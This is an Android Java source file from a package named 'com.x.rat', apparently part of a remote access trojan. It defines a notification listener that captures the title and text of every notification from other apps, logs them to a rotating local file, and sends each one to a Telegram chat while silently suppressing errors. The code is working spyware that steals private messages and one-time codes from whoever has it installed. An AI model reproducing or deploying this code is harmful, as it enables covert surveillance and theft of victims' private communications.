package com.x.rat;

import android.app.Notification;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import java.io.File;
import java.io.FileWriter;
import java.text.SimpleDateFormat;
import java.util.Date;

public class NotifListener extends NotificationListenerService {

    @Override public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            Notification n = sbn.getNotification();
            if (n == null) return;
            Bundle b = n.extras;
            if (b == null) return;
            
            CharSequence title = b.getCharSequence(Notification.EXTRA_TITLE);
            CharSequence text = b.getCharSequence(Notification.EXTRA_TEXT);
            if ((title == null || title.length() == 0) &&
                (text == null || text.length() == 0)) return;

            String pkg = sbn.getPackageName();
            if (pkg.equals("com.x.rat")) return; // Ignore our own

            String line = new SimpleDateFormat("MM-dd HH:mm").format(new Date())
                + " | " + pkg
                + " | " + (title == null ? "" : title.toString())
                + " — " + (text == null ? "" : text.toString())
                + "\n";
            
            append(line);
            
            // Auto-forward to Telegram
            Telegram.sendText(Long.parseLong(Telegram.CHAT), "🔔 NEW NOTIFICATION\n\n" + line);
            
        } catch (Exception ignored) {}
    }

    private void append(String line) {
        try {
            File f = new File(getFilesDir(), "notifs.txt");
            if (f.exists() && f.length() > 500_000) {
                File old = new File(getFilesDir(), "notifs.old.txt");
                if (old.exists()) old.delete();
                f.renameTo(old);
            }
            FileWriter w = new FileWriter(f, true);
            w.write(line);
            w.close();
        } catch (Exception ignored) {}
    }
}
